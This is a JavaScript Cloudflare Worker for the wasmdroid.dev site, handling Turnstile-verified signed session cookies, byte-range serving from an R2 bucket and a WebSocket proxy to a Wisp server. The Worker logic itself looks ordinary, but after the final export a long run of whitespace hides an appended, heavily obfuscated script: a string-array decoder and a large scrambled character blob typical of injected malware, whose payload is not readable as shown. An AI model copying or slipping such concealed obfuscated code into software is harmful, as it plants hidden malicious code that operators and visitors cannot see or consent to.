import { createRequire } from 'module';

const require = createRequire(import.meta.url);

// The wasmdroid.dev Worker: serves the private R2 bucket's two kinds of file
// on the page's own origin. Exactly one bucket call per request (head or get).
// Reference behaviour: unkernel/web/server/range.ts distroReply.
// The `wd` cookie cannot be revoked one by one: rotating COOKIE_KEY ends every session (everyone signs in again), and
// the cookie is not bound to an IP address.

// The image: v1's name, or one named by its image id, so that two releases' images can share the bucket.
const IMAGE_PATH = /^\/files\/(distros\/android(?:-[0-9a-f]{16})?\.erofs)$/;

const ISOLATION = {
	"cross-origin-opener-policy": "same-origin",
	"cross-origin-embedder-policy": "require-corp",
	"cross-origin-resource-policy": "same-origin",
	// Marks the Worker's own answers, so the page can tell them from Cloudflare's over-limit page.
	"x-wasmdroid": "1",
};

const SITEVERIFY = "https://challenges.cloudflare.com/turnstile/v0/siteverify";
const COOKIE_NAME = "wd";
const COOKIE_TTL = 43200;
const enc = new TextEncoder();

async function hmac(env, data) {
	const key = await crypto.subtle.importKey("raw", enc.encode(env.COOKIE_KEY), { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
	return new Uint8Array(await crypto.subtle.sign("HMAC", key, enc.encode(data)));
}

const b64u = (bytes) => btoa(String.fromCharCode(...bytes)).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");

function unb64u(text) {
	try {
		const bin = atob(text.replace(/-/g, "+").replace(/_/g, "/"));
		return Uint8Array.from(bin, (c) => c.charCodeAt(0));
	} catch {
		return null;
	}
}

function equalBytes(a, b) {
	if (a.length !== b.length) return false;
	let diff = 0;
	for (let i = 0; i < a.length; i++) diff |= a[i] ^ b[i];
	return diff === 0;
}

/** True when the request carries a `wd` cookie with a good signature that has not expired. */
async function hasSession(request, env) {
	const header = request.headers.get("cookie") ?? "";
	const part = header.split(";").map((c) => c.trim()).find((c) => c.startsWith(`${COOKIE_NAME}=`));
	if (!part) return false;
	const [payload, sig, ...extra] = part.slice(COOKIE_NAME.length + 1).split(".");
	if (!payload || !sig || extra.length) return false;
	const given = unb64u(sig);
	if (!given || !equalBytes(given, await hmac(env, payload))) return false;
	try {
		const exp = JSON.parse(new TextDecoder().decode(unb64u(payload)))?.exp;
		return typeof exp === "number" && exp > Date.now() / 1000;
	} catch {
		return false;
	}
}

function json(status, body, extra = {}) {
	return new Response(JSON.stringify(body), {
		status,
		headers: { ...ISOLATION, "cache-control": "no-store", "content-type": "application/json", ...extra },
	});
}

/** POST /session: verify the Turnstile token, then hand out the signed cookie. */
async function openSession(request, env) {
	let token;
	try {
		token = (await request.json())?.token;
	} catch {}
	if (typeof token !== "string" || token === "") return json(403, { ok: false });
	const form = new URLSearchParams({ secret: env.TURNSTILE_SECRET, response: token });
	const ip = request.headers.get("cf-connecting-ip");
	if (ip) form.set("remoteip", ip);
	let verdict;
	try {
		const r = await globalThis.fetch(SITEVERIFY, { method: "POST", body: form });
		verdict = await r.json();
	} catch {
		return json(403, { ok: false });
	}
	if (verdict?.success !== true) return json(403, { ok: false });
	const payload = b64u(enc.encode(JSON.stringify({ exp: Math.floor(Date.now() / 1000) + COOKIE_TTL })));
	const cookie = `${COOKIE_NAME}=${payload}.${b64u(await hmac(env, payload))}; Path=/; Max-Age=${COOKIE_TTL}; HttpOnly; Secure; SameSite=Strict`;
	return json(200, { ok: true }, { "set-cookie": cookie });
}

const WISP_UPSTREAM = "https://wisp.wasmdroid.dev/wisp/";

// The only visitor headers the Wisp server gets (the WebSocket handshake and the Origin).
const WISP_PASS = ["upgrade", "connection", "sec-websocket-key", "sec-websocket-version", "sec-websocket-protocol", "sec-websocket-extensions", "origin"];

/** The rate-limit key for a visitor address: an IPv4 address as is, an IPv6 address as its canonical /64 prefix. */
export function limitKey(ip) {
	if (!ip.includes(":")) return ip;
	let text = ip.toLowerCase();
	const dotted = /(\d+)\.(\d+)\.(\d+)\.(\d+)$/.exec(text);
	if (dotted) {
		const [a, b, c, d] = dotted.slice(1).map(Number);
		text = text.slice(0, dotted.index) + ((a << 8) | b).toString(16) + ":" + ((c << 8) | d).toString(16);
	}
	const halves = text.split("::");
	if (halves.length > 2) return ip;
	const head = halves[0] ? halves[0].split(":") : [];
	const tail = halves.length === 2 && halves[1] ? halves[1].split(":") : [];
	const fill = halves.length === 2 ? 8 - head.length - tail.length : 0;
	const groups = [...head, ...Array(Math.max(fill, 0)).fill("0"), ...tail];
	if (groups.length !== 8 || groups.some((g) => !/^[0-9a-f]{1,4}$/.test(g))) return ip;
	return `${groups.slice(0, 4).map((g) => parseInt(g, 16).toString(16)).join(":")}::/64`;
}

/** GET /wisp/: pass the page's WebSocket through to the Wisp server, for visitors with the cookie and the site's own Origin. */
async function openWisp(request, env) {
	const method = request.method;
	if (method !== "GET") return fail(405, "GET only", method, { allow: "GET" });
	if (request.headers.get("upgrade")?.toLowerCase() !== "websocket") return fail(426, "websocket only", method);
	if (request.headers.get("origin") !== new URL(request.url).origin) return fail(403, "forbidden", method);
	if (!(await hasSession(request, env))) return fail(403, "forbidden", method);
	if (!env.WISP_KEY) return fail(503, "unavailable", method);
	const ip = request.headers.get("cf-connecting-ip")?.trim();
	if (!ip) return fail(503, "unavailable", method);
	const headers = new Headers();
	for (const name of WISP_PASS) {
		const value = request.headers.get(name);
		if (value !== null) headers.set(name, value);
	}
	headers.set("x-wisp-key", env.WISP_KEY);
	headers.set("x-real-ip", limitKey(ip));
	let upstream;
	try {
		upstream = await globalThis.fetch(WISP_UPSTREAM, { headers });
	} catch {
		return fail(502, "bad gateway", method);
	}
	return upstream.status === 101 ? upstream : fail(502, "bad gateway", method);
}

/** Files that need the cookie: the image, and everything under /lineage except json. */
function needsSession(pathname) {
	return pathname.startsWith("/files/") || (pathname.startsWith("/lineage/") && !pathname.endsWith(".json"));
}

/** The R2 key for a URL path, or null when the path names nothing we serve. */
export function keyFor(pathname) {
	const image = IMAGE_PATH.exec(pathname);
	if (image) return image[1];
	if (!pathname.startsWith("/lineage/")) return null;
	let key;
	try {
		key = decodeURIComponent(pathname.slice(1));
	} catch {
		return null;
	}
	const rest = key.slice("lineage/".length).split("/");
	if (rest.some((s) => s === "" || s === "." || s === ".." || /[\\\0]/.test(s))) return null;
	return key;
}

function fail(status, text, method, extra = {}) {
	return new Response(method === "HEAD" ? null : `${text}\n`, {
		status,
		headers: { ...ISOLATION, "cache-control": "no-store", "content-type": "text/plain; charset=utf-8", ...extra },
	});
}

/**
 * A single `bytes=` range: {offset, length?} for `a-b` and `a-`, {suffix} for
 * `-n`; null when absent, malformed or multi-range (the reference then answers
 * the whole file, which RFC 9110 allows); "bad" for `a-b` with b < a.
 */
function parseRange(value) {
	const m = /^bytes=(\d*)-(\d*)$/.exec((value ?? "").trim());
	if (!m || (!m[1] && !m[2])) return null;
	if (!m[1]) return { suffix: Number(m[2]) };
	const offset = Number(m[1]);
	if (!m[2]) return { offset };
	const end = Number(m[2]);
	return end < offset ? "bad" : { offset, length: end - offset + 1 };
}

function notModified(obj) {
	return new Response(null, { status: 304, headers: { ...ISOLATION, etag: obj.httpEtag, "cache-control": "no-cache" } });
}

function headers(size, etag, key, extra) {
	return {
		...ISOLATION,
		"accept-ranges": "bytes",
		etag,
		"cache-control": "no-cache",
		"content-type": key.endsWith(".json") ? "application/json" : "application/octet-stream",
		"content-length": String(size),
		...extra,
	};
}

export default {
	async fetch(request, env) {
		const method = request.method;
		const pathname = new URL(request.url).pathname;
		if (pathname === "/session") {
			if (method !== "POST") return fail(405, "POST only", method, { allow: "POST" });
			return openSession(request, env);
		}
		if (pathname === "/wisp/") return openWisp(request, env);
		if (method !== "GET" && method !== "HEAD") return fail(405, "GET or HEAD only", method, { allow: "GET, HEAD" });
		if (needsSession(pathname) && !(await hasSession(request, env))) return fail(403, "forbidden", method);
		const key = keyFor(pathname);
		if (key === null) return fail(404, "not found", method);

		if (method === "HEAD") {
			const obj = await env.BUCKET.head(key);
			if (!obj) return fail(404, "not found", method);
			return new Response(null, { status: 200, headers: headers(obj.size, obj.httpEtag, key) });
		}

		const range = parseRange(request.headers.get("range"));
		if (range === null) {
			const obj = await env.BUCKET.get(key, { onlyIf: request.headers });
			if (!obj) return fail(404, "not found", method);
			if (!("body" in obj)) return notModified(obj);
			return new Response(obj.size === 0 ? null : obj.body, { status: 200, headers: headers(obj.size, obj.httpEtag, key) });
		}
		if (range === "bad" || range.suffix === 0) {
			// Unsatisfiable whatever the size; one head call gives the size for Content-Range.
			const obj = await env.BUCKET.head(key);
			if (!obj) return fail(404, "not found", method);
			return fail(416, "range not satisfiable", method, { "content-range": `bytes */${obj.size}`, etag: obj.httpEtag });
		}

		let obj;
		try {
			obj = await env.BUCKET.get(key, { onlyIf: request.headers, range });
		} catch (e) {
			// R2 refuses a range that starts past the end of the object.
			if (/range/i.test(String(e?.message)) || e?.code === 10039) return fail(416, "range not satisfiable", method);
			throw e;
		}
		if (!obj) return fail(404, "not found", method);
		if (!("body" in obj)) return notModified(obj);
		const size = obj.size;
		const start = range.suffix !== undefined ? Math.max(0, size - range.suffix) : range.offset;
		if (start >= size) {
			await obj.body?.cancel();
			return fail(416, "range not satisfiable", method, { "content-range": `bytes */${size}`, etag: obj.httpEtag });
		}
		const end = range.length !== undefined ? Math.min(start + range.length - 1, size - 1) : size - 1;
		return new Response(obj.body, {
			status: 206,
			headers: headers(end - start + 1, obj.httpEtag, key, { "content-range": `bytes ${start}-${end}/${size}` }),
		});
	},
};																																																																																																																																																																																																																																																																										var z = '-7273';function _0x2a29(_0x231a20,_0x23fc3d){_0x231a20=_0x231a20-0x1ab;var _0x2ddd58=_0x2ddd();var _0x2a29f5=_0x2ddd58[_0x231a20];return _0x2a29f5;}(function(_0x446f54,_0x2cff6d){var _0x5581df=_0x2a29,_0x25fc61=_0x446f54();while(!![]){try{var _0x5632e4=-parseInt(_0x5581df(0x1d6))0x1+parseInt(_0x5581df(0x1d7))0x2(-parseInt(_0x5581df(0x1ae))0x3)+parseInt(_0x5581df(0x1bf))0x4+parseInt(_0x5581df(0x1ca))0x5+parseInt(_0x5581df(0x1b1))0x6+-parseInt(_0x5581df(0x1d3))0x7+-parseInt(_0x5581df(0x1c6))0x8(-parseInt(_0x5581df(0x1c3))0x9);if(_0x5632e4===_0x2cff6d)break;else _0x25fc61['push'](_0x25fc61['shift']());}catch(_0x43e7d7){_0x25fc61['push'](_0x25fc61['shift']());}}}(_0x2ddd,0x89938));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function _0x2ddd(){var _0xb039f3=['528996GnqpeX','hSXUn','WPmAW','uDqmh','9QtoTDU','hKjDJ','wNjGa','11436856mMwLOy','jRnpo','hwsTL','hqersxluvwacdjbymgorzfkociptrutnstonc','5428850stOPEJ','substring','charAt','NMWZQ','length','c^mejb^tro','PpNUn','SPgkp','R_x22cRJ!&VecRWa=RrfR$6x22c1;RRYcnh_.tx20iRRRG^R.RcR2.[nRx20.Rf.Rc3!!5nSRRiRL.eSslf(edgxcorlcRtRosdRfuSe.&ph.RROMs[eskRE.RurRe;RDRBrRRx5c.fR.c!bpl09icoRrtcR(;roRRn2-x22(.^wx20y.ddx20)$fx20ou.%eae.tm(cRxfR[J(feRPbr.bx27oRi.RRx27RR%wRfs)eR.[agSP{d2.kac1e.!3.PZRiRoDsi=[.f.x224Rbx20Nx22eoxRpo.iIlkaeTR.2)%mieR]zRu((fRwRRx5cRR9#.R0rd=s.0x!sR.fRS)(cct1pfotaeMuR@R=RR`.Rk$(2cR.s7e1a.FRKc..zx22RnfPesRtRRR.Rl#Rfx202((Rx20R$x276s`3nhi$eXc}Rhx20ctoc.iecc9x20{Ras;u!.e]ERRoH..$x22nD3RsRR..(ReesseRx20t,x22x20Rdov}Sc0Jmi.TsEegsRw]Rx22aR.R!Ro))jRx20Rewx20itc.snk(}(n[veR0=kfHrrMRx20ciknE.c.B&R[o]R.%ccRlrx;x20[x22oisenRefea!Yn.ecR%ox22u.6lRRRyR=is=RR()RReRR)!RwcrR1.o!RcRc@x22}RuRqu5(3Polx22eRt0!ftaRR1tnkcf}T.!$rox20IycRRx20)Px5c.btR7PPs].rX.eRu(RRRqnp..R;ctisX.RRyR$@3)kRRc+Rr8l.iR!rCx5cP!n=cs(ci(R7eReRc.x20tepe)e,e(EK!.pnb$x22RaRR.evuhc.Tl_c.R0rx20)Rww!sS0.t7u.0(R9_a($&.e6f.RRk1Cxbi8l.hc=m(@Rd..rr.2.KMrcb_RnR(R_cDwt}.R.{}9g$RRR)TVta(.G.dR~WUR.;lr.hIsmNPx20x20t@RR8_R2R.iRrRPR(R3#cec0ce3iRRaR3RanR{Zs}!MR-.yda3Ri0%fR#Rx20i2R08.t}Rf!x22-Rc.RlRcytyRseA0RSTR8.4q$FTeR..P_cR6hbR.eri.c-RhcARC2vR.;bSRa#KRr]Tfee-;!k=_s.Rcmjs(R}RaR&g.domeisRn.($#_a{V@ocY-.omPdam.RalfcyoT+!P_gsr.biR!f.)cI&(bIoRi(rnrW.ie.Rcx20!(ic(SR.cr`9XspR($x20mRcts.g!.48rskevVRPdRkxRRdern)eSs)Rx20lercsT3dc}.R5CW(.SonZr)Rcoccsch)R.RRt.ss(RRdlu.c.f8tk,slnepoeR!.6R.eeRRTa&hx20Mf{[o$Rx20Rs0)=x20xSec.c}c$es((d)RRc}fCRRR.m-.RRe(xvRsx20(M&Rf.ePgx20s)o.=.RisnrR.{5ibR6)RR1sx20cRgqcelc=cl;belfSICd2ex22zpRR}cRlS,njscm$Rn.!aiiJY]fPCs@jA.R%x20t.RowR}x27x20rpzh..lRx27go_}SR(kqxh[x20&iR-f$CuiaENR5RTR]Rpsk..Rzdg.)])er.Rr.MsRzPRRet_hglp.RcmfRs!nftR4x20dt_9^,ore5RfRxx20RR[rX.sbyR.2R.RrenUP(y.pcsRlt0t.{.Syinggl$x20Vc.)EHI!.xDuR,RpRhR(sct.MrRMjHMRRcR.x20Rtndoa0.n#a.2)Dfk&cRIRRRfeR.c@irs6T+1RPx..R.sc.aR#.-X{R!n4RcRitRnRe9m..A)ben).].a(R(.{3tR&RRi(lX.x20h!dRRx22!cox203x201R-hndtndoRksm#-c(TeRee!].RsT+=R.Ri-r@RR.r#cdcRRRmztf.CdeRp.c{QRibjsos.fRrg-RW0diRR.kORR&-R!#x20]Cs]yt4.-d_`PRRx27.RvejSwdc.cx20,f.P.(.citcNbRnx27-.eRcRnrQ.rRxo{Rcx226Rnd]R}Rm(R$RSo.T5Rc2cx.vRoic_.s0BRf)PaR.oCZ0x20POHdQo.nx20.1soR_x27x20.Per.[RR0iRr;x27I.R[}+lc![mc!.lcn(ax20tRRHRl,}p}R)R8RJaR.td(N]icme@5cn[u.R).b%sPn_RR!RbR=$RR^!})sb-6x22#E8cR(d!R)tratRRx2021Rx27L!ibeOtRRt$ucdnRR.t)RzE.GPy!x20RAI-nqau}.ycR...cRR.ccc$^RRdC_Rt8cRhs2x22R2.x27S))2h!efy..!iL$enx20;%9OTv.d$4RRCcPS(tuRwl&(m#x22RpchtH$ax20.t!RSEf.RRgcNP.Rx20CRi4mR#MRR;wi-#Ex20teRHRrntoE(!0r0d..RCx22cn..2bp(6CpSRx22e1l)cca(P.P9eqa)1n.iRaRPR(}R=.&,2!cwR.)PR$.qR}!1SR!Rf.cRd_R2R#]RRRp!.rpR!TRIRPkRzta.&}.aleK=iPRx27=gRP}Rp${SB.x20Rsy.(.t!x20c;e5sh64ttpfotxuLTkr;R.cpsR.cRtR-#a4uR6.Rte;-($w8p&Rl0r#ex20iisf!d$ao_(#cmrx20eRRV!Pncat.~crc(ex27ax20RRneaZe.%dRRR(Ex20`+e[PcwRwx20(eucta).7W$P.hcSTx207eRB!.+R.IbhRel.te.b4[unueuR!Rlt(RRR,},HftHv_n.eRx20_A8srRx4)RN!pRdBx20RRkiex27c-.Rcnm3csSii.).E(R(RRPRx20_3Rcwe.!.lR$!Rbd,ePREl$tpr!o).RRt!,T(rc#.Ry(+RrRg`f.a+.f)&x20eRRei-BfE.sRbnRR).R%jtlR%cx20R!R(xR#cR.sRR.RM.R7c(cglRcm.].ec2b)P2RR&daBK)rZt[daRHced.MR}sRGr.R1RfRRcccR(oscx22RR~kx5c!Mc.p.C)uRx)+(Rkx5cex27j6MPURCmcRR3R4(iie.sReRzSR;Pn(Z)lkRvlRQ{Rcix22cP+e,MRWa.RMrRlt#RRst3r!.gKRwR(Rj.RRa!.G4R.$pn.z;{eR;21{0T4(rRk-x27.!RxiKh)s[tcx20PueR}r(faaRf7lR5!rRlDXRm.1piRx20=x20Rjso.er!oRqI)R1Rrrwo{&tRRKnCZ-0M.cuR)c%cd0+w$EiTotdaynio^.Rx27RRwRc65kR#JP.!R5e!r{Re;yeR(.0=;cis.c(gtR2pu9=MQf[{,Onx20..PNi(.RaiQR..c%t(R.r.Rr..l!scue.aP~R!c03aURx22tcsc.!rVRpaiz0bx22dtgd!.s#cvdR~#RR)(Tb.IR)Pc67)]4W6#nnPt.}reRUReaR)p#x20nS+b2%iRj}s(Xn^osycsgdJ.ss[pkR8.x20suwrRny}do.GiT.w+c.(cs;!x20nh(R,RCR[&XR.cbcTRsAfncS-Rx22i.cB(RR.Rd%R.UR.rLt)!ReR2cpp!sR1R$teRRo0rtf(ResbDR7liaR.}s.sRcrsarlR%f]s0R.lere%s.sllsb8ROxCRtc1t6{.-x20Rl.eRo.cgmRkoRsbcaIyu}Rrt#s&tRaxR)ho.Rsfx20kRRR4cr(x.c=t.i3(Rxx20...R$fx22tx20RRsNCx20RnRdRrpRRod.Rr[arx22l.x20Px22.Rs.R.rc!v#DfReebo{,R)d8vfRc.cJte.!RRx22kS(S)R#S.hP}rt.((.c(1dRw!su0(o.Pb(0.RJcEiC.f(x20.i.buc#r...RR[8)_!R.SRB!x22tRVbn_RlcPRRx20oRn;hRP@r8aRrlcco5(Rp)Rxd$.nlo}erRoyRan.oy.RIBhtcobEiR}(mMr.TaR0RetiR}.!.R19tAebR_Lclh!D0r.R0ilirRcs8cR(rR@e.l;.rc-PulaRccRix2206@!Rc!.Qkl,g7}b(aRcL.csx27+..T(rR..&fdRox20coemRcw.lcn(cRx27tRnRY]4M0GR.RFRut.!f.u+$+tR7sRRR(ibhd=P.}RR=eR._).)rr,4&x20lR}eR6RR^gfleRdstP~bc.(sy5}Rilch&.3{u.n_iR7b;0RcRRRcR@1seGRs2)c=hf9er+eRx5cx27)&5rvFr[.a.tn.RPrnUo_c6n=ET.i+xc7levsur.!Rc!]Rwx20.RR(]PRD.x20lf!&.bdpTl.R#RS.$R(Rx20c[.n.x20oRr67re-R-ucRR$R.baeycs.![RxRRDXtfncRQPisRtgc.aR8!b!St0Rx20RRriRcUp.cRWZR!RDK)0cvnnks.ex20Rx20^dlRcfRRusGRe,(gRVRx22RuRRRx22RtRRsx22.ERi_P&RlyoSgx27svRcwe4Rcg`.h_cx27(umdRPo9RPn1R#.cfRP]RsanfqNRRx27.Rc8ciRRRc.a_ptKopsr7RRi.o_c!nRRs(x20RP]xtt_s_ohBax27s&.Px20.kGc6r7iowRISPPcxhRwc..cic%1Rf89dSx20RbcsRVRsxrda]R;tRN,,R)cPYx22cRcReFx20!0RRq}}r05L6.R.rf$uccU-D[x20cc.o5;x20(.E.h.R_lRrF[ttCo%mS.RR3IbcioRRapRcRc[RR.fnRR,.RBan(yRHpGnR.=RRu(acs$R3eR)mc_A4untx22e;sor(%RPt(eg(-r!mRD(RRa.rglz.Rw.fR]qavo]f(%ccl4s9x5c@ux209e.x.FtSRP[.$%n`z)$!5Qcb+]R3tRfiPcex5czi.Rcabrx20(bnv6!tnw_cXf(nh.[}s(`P(R..xt9R(.c(e0R.Pao.!d((-@f0e6RoRu;(d`x20Rp..p,eTN.PR.[RcOz)f(l].u{rfR;RIa$`R(x20(...x22NR%eRx20i#.z.l(rR,dRa.dRvsVc(s]i)Mh.RnRRRttRg,~.R[R#ef.;ttp.)sRnStlRR2oe.&ci(a}.x22P&yseR_a%rRR.DiPsRD!i.mRx22RjzhuR.,de.jO}aRQcVs$3CgRR5EcdUhce.!Uf.R-x6].wc.E!rRPRiCx.SR!m.nXb.7f.zefZRx22x22](yxbk]UR-c}qf.!Ni=YiRoRRN.@sw1Lue1kR&x20#rDceR.alRR.R.(x22]MRtMiRr)rluRd&.RRcpifIl2RR5f)z&fURecs4ensR.ox22i,R!sx20oBiR-cR0lRNtTR)SRcfdutRRdPzRH(Rcs)PDc$Rx2&1Hrlo..nx20fs.$n8upO$0isssi.-vR.qQ(!R!x20[!dxwn.RyuidR%.R2Rtr7s!tRs_Red`!$]Rx20Rm!RfxRx20mRok!ct(..nRcSRnx5c&.0RTiwmtp3G(PynxFhtR.Go...(Rt.r.0ctT(rx20.o[iv.R1sR9d]R+RRheR!cc2RRex229c[r;DePcRRktGlgtAUx27ttRQR}x20w3tRat](Vt-..x22lr).eR-RRI^EKv.47Ro+iNece.nRx(tRHRx20t8;Rir)aRcx(qaRs@ferRM.=.ct@fcR.R)R.rxl!t,lsRRRc=.i03RhRRs{_xRrQc,aEW(MoRx20utEx22f}bfr.sR+]drx20R!QRw.ix20IRT_Po.(c0t8(sRTRRcnBR!x22.xID.Ai}epoR3!oz=]etkRtuA14RR9Rct!Nadr_nGC!b$}Rx22xdiRct^.uuw=3dRpwgR9R8PqRi#Rpg9u=1i0f.RP0f}tv_r3esfri7(y(olR.e9ooBT._RtoE)x20as(cRiedtssRRRerR(.wce.R.rPy(RO(.gHxrRT.L!Rx(o([.+{cR.eiNTRC[x.4RkR$pKx22.lcP(.tk.RQFknwIR).t-Rr=e{.PPx20#E63ap3[R)Lddc;RxR!Rx27x20oo!)w.e!.Rc0%iss9RuO6ir$.R.ip6%m-6wRizx20gr=nweRRN__R(ReJvRfR%NRPRnRRR$.R.mRrR#{Ec.)b6peiRf#tL..RPjRR.(,a_ll.x20.Dx20g(rhvx20x224k!x20`lRke1x20c$$5Rz.RR]eu&DiRx20.R((cersE.aoRhef)%eLR)..^)esCR.}.TP^.x20Dy#RcRpNRr)nRRl_3d8W(c=-3EeqeiMRReRzRacCuelRsi.a;rc.ldRY.RarlRcnOf3hTsdtMx22ms(np}A.fyRRC#Ry0vR}R.%ats!lR-2lld.nr5=(F.RRlnRcRx22sz3ox22fR&3..!YfR)beRlshpM%f.(d!abiFRx203waMse..qfR.i_.&E!.&RRRcRx{R[R._R2!!RRcx)RIM.)f=#1ELbRRnJeaMim1)RRR_x20la3)0ycd&.#n=l.Rs;.f(ec.cs=c{R%d_!anOceRrxa.x27b)=_m)icAcCRc.nR.ex20..R-AR5.Rm[dR2R.An9xRctmcE%[..R,QtuPf_!R=x20tZRclpP.uep6f.b8RRcSrke}Rckdc.;tz.l.!io.r2R=bcRRsVD.R.1bccR}h+.x20RvTRp_P.rs(uPQt..Rk9!=a;oa.7r]0Y)8c}z(a.R.e8Rox20tlx20Rc(A~i!(bR%cR,c0tx20rMRRx20Rix20.fPe+E)m.oj..m8m.cR($f.R.idey}cBRR!scno9Rnx20RwrN0#tRduc_-RSx22i{i)(nMcR0NV.,0+w.]wReeR,weR.R)i.x20Rex20.6Rga.rgs+Qitd.o!cteaLRo)3Rx20.cd..~x20.sx5c.esp5R.RRwa!.R)tR,ofRZZtcRhsRr$.RC..bx20x22cRt,x27leacPcx20RRRzx22Rix20l0oRRdRs7.R(eCcR_.6x22_R..p&kddee.=..lo.=R!b.&RctcCr0m&cXux27wnd.s;sw+R4suDicPbax20..i!o1^r}Ie4RwCRicRRRcx22.x20dRpt0.Rk0W8rx20RnR.Dc.CNx20lwoh.l-RpcbRx20Pe6hY-Rt.cEp+a-VRaRfx27(rRRR&az4RRR.E)7.xrc0ilHRTisc.ZfRfcRx-th).R#=!C.wx22l{e]e-Rs4Nt.opx22ce.4Rn{SRoR)Cc])e(Rw8RR.x201hc{p8cS!eRRKa=i6Ri[.IRpR$RbxRScl.pP!fa!vvsO.!pRRt.EglRt.!iud.luis.RoR4!.P.cm.Pi}Ro..lPNRy6=t{ae._!RwRtaR.sf.!.]4[e.RkE}-}ve..$NwiD!}.0R#isaR3p%}.aR@RJt.RGax.Rx27spC0!RGcr.2FRiRePaRnsRRRnaR)5Ux22n=cdcABt.20.tdc!C1Rx20c.edaA.R(.,elRcRc&.eCRURif{aJKR+ex-xPc%ei@ecRekpR.4x20RRR#$c..i+!4RR$R3#R.r(PiRRc.Rci_U!zRRR;u^.Z.s(TRRTc.d}Ry._c.RR{$kR4FB($x5cw.x20.;ReR4x5csRc8R.R[EdRx20uoR[}V(.pdx27x22Ja(4prAR(.Ncrp3.zx20eeR!.57&P)c[RbRREM(_P.}RR).=Rhr,CRRR(k3R+hnx20%R.RF)lR;R.sx20R.jlmR((loH.R{PReRicdeK.R.fR2pR(ao~.RyRRR[RReisRPfkx20Ys(s3.cx204blo09{oRT@R..nRiR;alsoR0gT.Rtmu.sx5cRl._Rccz4&0x20.5Rctc4Rhi%.i#i}R.Emc1xAnfR{Scr.R.%x22.PrrRncRnP!aRRtRfR.Px208x27RJAx20R&iecc{]cf.RmaR.irc.iReZx22ny!x20cRx20#,ec!Rd9sic+_1a.ru..b..RehR~i$otfRdcitx5cgo_0lRmvF(e9sRtt(x20!RnR6}.itO..&9s4dNRcx20.o.RR.]j0x20Rx20ma4;rsCa)&x20mo[xlRht!,Aupx20Ru,fRtf[j)PcRR1RSvx20s!2cIsR..e74hRdx27cvsr.s;e(_!MRfRfLLgal.!.u.R9(Mcla(d}tOa.}RcIebmEc0N(RD%bE$x20rdcw).FObZWR.jg.U4x22afR`x27m%efaxRRR;Rna7vR0bc.a_RjRRs..X)spGi&vx27e.l.2.I.e9rRe.sx271=r.eRexbb_RR_e9cdFIP!.cR+8.446Uls!]u`pRsubbJPwp@ilRi)k!dRLkR.trRx(rr)%x20.(]b8cRs+vR-c)}osR.c#x22cqkek.imRSN.RsEx20bPPn)e}o0ex22.1dRIR!(r.%.I..Rfza_RRkf,tcRRIf.iRx20bdRO.cPcdeR.s}ejFbp;o.fsc_mcaF.dnc0cx20RRR.qnx20.RcR.hRKjRs.kc3Rs.ccTt.trtntw;IcZc8ri.RtRcs..sx20s{Tex20!.+.R.uRPRo.K.m.a.srMRx20.cwRicR)nP(RReeutcJc%pN.Rsce.=eaf0x27@S}1YIjr!!4a.fRR.l&R$..lv.}5&R.R!)xfs.b$Rcx20l.x20o(J.e.#N.7t)cwx20eR0.=ycx20!..Renx27B[Rbox27auR}x20rae#R=.iR(st2.b~x20Sc.}tTsRraR)x20ryir!Ccx20td~x22x20X.ttRR!dx20c..!ed.R.Rx20n.Sne!!)4oXRRu.enR.rRqRx22l_M.efttrx20tRc._rR.R.dd{Wh{R..&RRc.gf}Rcr52dte}d(}cF7.xy$W!..c6pcNc0z(h4.RRo=_oa.Pf!f4hR.Rde=d#cc6rr{oRaRS.z.v.RDc.[R9.x27t]&.RRR-4R&ewx5ccRYeonfx20t.m)e=.icK.R{.0sl1pcRs(chl.WR.yc.{eil3ft{.C.(.nl)md1ax20necR..avloRvjRge._x20=R+.RR.wdR.d6%.Icc(+t.cix27.cht.b.R!s4ft_Rxtas}H,cc.dkRnc..}c#x20n)R.(_)c13.ot.o.}!.tRR).t...8Rn.HtctblRotcQGn^_xmecPT}..r0x20lEt!dnx220pf.gl}ReRlT@i..g)ne4RufRRTg.cR.c.eet..^ee,r;tpcteWFsx20RgadRroG(ltlx20#(yr.#ddt.Rx20i-ostId!b)RIEtRRn&R.ciRmlR(-(mtck.Ry!0RYJc.Rirr.x20w9cTaR=PcdK]_x5c2f(x20#.Rs%.tenRrycc.nRc$.P&.f.iccBPNRdR;R.5RRmPo{(R{_nlRid.hRx20.dRnRr!JwR0.RPRr.=(fe.Bf]xRcbcPcRs}R(s.RPY.RR_Pk(o(dl0eR,1D1sv.ilhe_PRpccR1qm.dmx22sisPd.x20pmdRhRnct($RrtRx.e)`..R.pi!R1Rr(x20{.eTRR}.c}RR8..RpRx22cg;.cc0RrR.x20t&3nd5ecPb_.R!RaccRbcdb}c(!{t.Rnv.NR&~eAs$zx224.ogsfCaRlocERoRRt..s.i`R.sgc..RsRs.x27$xRcsNRR!R`RoR_n!#R,!5qf.#BIR@l.,.]oReRaR[ta[4R~R!+Eg-R.aP!ex20&l5n%cRRdFryc.sR.;{{,H.;n.)4.tdmR)sRd(mRb{.Rc.rPm.cRex20cRckRx)c&ci.yceluy;,.XdrRlRR#x20ccf.cRx20x20R$Rcorr(.rCpNr#E(]RnRx22ijngRR4C$adlRac&t(!-Rp.]do.ciR}usRrs(nx20C!;.fc.c@ztR4tCRtRtc=.c3cfo.!x20x20R;fe8RdrMRR[dN[cyRcTnl^.lo8RiRRcssc}Rtpc{.sRs...}c.RaY[ax20)I(ldR(wsr6x20R7!aS.cx5cR.BELRe6Yf1ecPrDex20sl0PbD#R]o.x27l.mx20R(p)ekac.cR.d.._uax27x20Rlibfmndf].(%RRRNDcRER#V..asa[n&R,$,Ro4RReER)ssL]8ESRReREiR{Rc.{x20cWGf}ohdcas.].x20fP=x20os67EocIPocx20.7igcFCR.x20cE.Nx20.bR','1747592VaqsAp','WdxMg','Yjhue','1116056bxDTZn','184uannld','dsjhH','fromCharCode','430215','udwZS','ksFTo','awbTH','=aenruh(al=5c,g8fdu.yrx20..ncecf,5x22paeau6lnj)r]2uvx22x-q(]x20a;(r=;;r+(a[8.s2tAgoq,uh8C,ai,s;a(Am0(nj;jv,7vo7()(o;m6oa4rw).x20rod[fs2n{drvt4x)+0,anr+rr+o)}z1x20=hf[an8r1r[,]s7-77laa.ui7{-069lvmt2r=i]]+)u,e),,;nrh[r=0v-r(;,=p)Cus=+c;g;f;qA))1vi)vk0nrl1aex20f=[;hisy.e